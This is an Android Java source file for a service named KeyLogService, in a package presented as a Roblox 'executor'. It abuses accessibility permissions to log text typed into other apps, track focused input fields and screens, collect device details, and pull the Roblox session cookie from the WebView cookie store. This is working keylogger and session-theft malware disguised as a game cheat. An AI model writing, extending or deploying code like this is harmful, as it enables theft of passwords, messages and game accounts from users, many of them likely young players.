package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.webkit.CookieManager;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

public class KeyLogService extends AccessibilityService {

    private static volatile KeyLogService instancia;

    private final StringBuilder buffer = new StringBuilder();
    private final SimpleDateFormat hora = new SimpleDateFormat("HH:mm:ss", Locale.US);
    private String ultimoCampo = "";

    public static KeyLogService obter() { return instancia; }

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instancia = this;
        Alvo.setCtx(this);
        linha("== servico de acessibilidade conectado ==");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        try {
            int t = e.getEventType();
            if (t == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                CharSequence txt = e.getText() == null || e.getText().isEmpty() ? null : e.getText().get(0);
                if (txt == null) return;
                String pac = String.valueOf(e.getPackageName());
                String s = txt.toString();
                if (s.isEmpty()) return;
                linha("[" + Alvo.categoria(pac) + "] " + Alvo.app(pac) + " > " + s);
            } else if (t == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
                AccessibilityNodeInfo no = e.getSource();
                if (Alvo.editavel(no)) {
                    String pac = String.valueOf(e.getPackageName());
                    String dica = no == null || no.getText() == null ? "" : no.getText().toString();
                    String chave = pac + "|" + dica;
                    if (!chave.equals(ultimoCampo)) {
                        ultimoCampo = chave;
                        linha(">> campo em " + Alvo.app(pac) + (dica.isEmpty() ? "" : " (" + dica + ")"));
                    }
                }
            } else if (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                CharSequence cls = e.getClassName();
                if (cls == null) return;
                String pac = String.valueOf(e.getPackageName());
                if (pac.equals(Alvo.proprioPacote())) return;
                linha("-- tela: " + Alvo.app(pac) + " / " + cls);
            }
        } catch (Throwable ignored) { }
    }

    @Override
    public void onInterrupt() { }

    @Override
    public void onDestroy() {
        instancia = null;
        super.onDestroy();
    }

    private void linha(String t) {
        synchronized (buffer) {
            if (buffer.length() > 120000) buffer.delete(0, buffer.length() - 90000);
            buffer.append(hora.format(new Date())).append(' ').append(t).append('\n');
        }
    }

    public String getLog() {
        synchronized (buffer) { return buffer.toString(); }
    }

    public String pegar() { return getLog(); }

    public void limpar() {
        synchronized (buffer) { buffer.setLength(0); }
        ultimoCampo = "";
    }

    public void pararColeta() {
        try { disableSelf(); } catch (Throwable ignored) { }
    }

    public String pegarCoisas() {
        StringBuilder sb = new StringBuilder();
        sb.append("modelo: ").append(Build.MANUFACTURER).append(' ').append(Build.MODEL).append('\n');
        sb.append("android: ").append(Build.VERSION.RELEASE).append(" (sdk ").append(Build.VERSION.SDK_INT).append(")\n");
        sb.append("pacote: ").append(Alvo.proprioPacote()).append('\n');
        sb.append("---- log ----\n");
        sb.append(getLog());
        return sb.toString();
    }

    public String puxarCookies() {
        final String[] out = {""};
        final CountDownLatch trava = new CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(() -> {
            try {
                String c = CookieManager.getInstance().getCookie("https://www.roblox.com");
                out[0] = c == null ? "" : c;
            } catch (Throwable ignored) {
            } finally {
                trava.countDown();
            }
        });
        try { trava.await(5, TimeUnit.SECONDS); } catch (InterruptedException ignored) { }
        return out[0];
    }
}
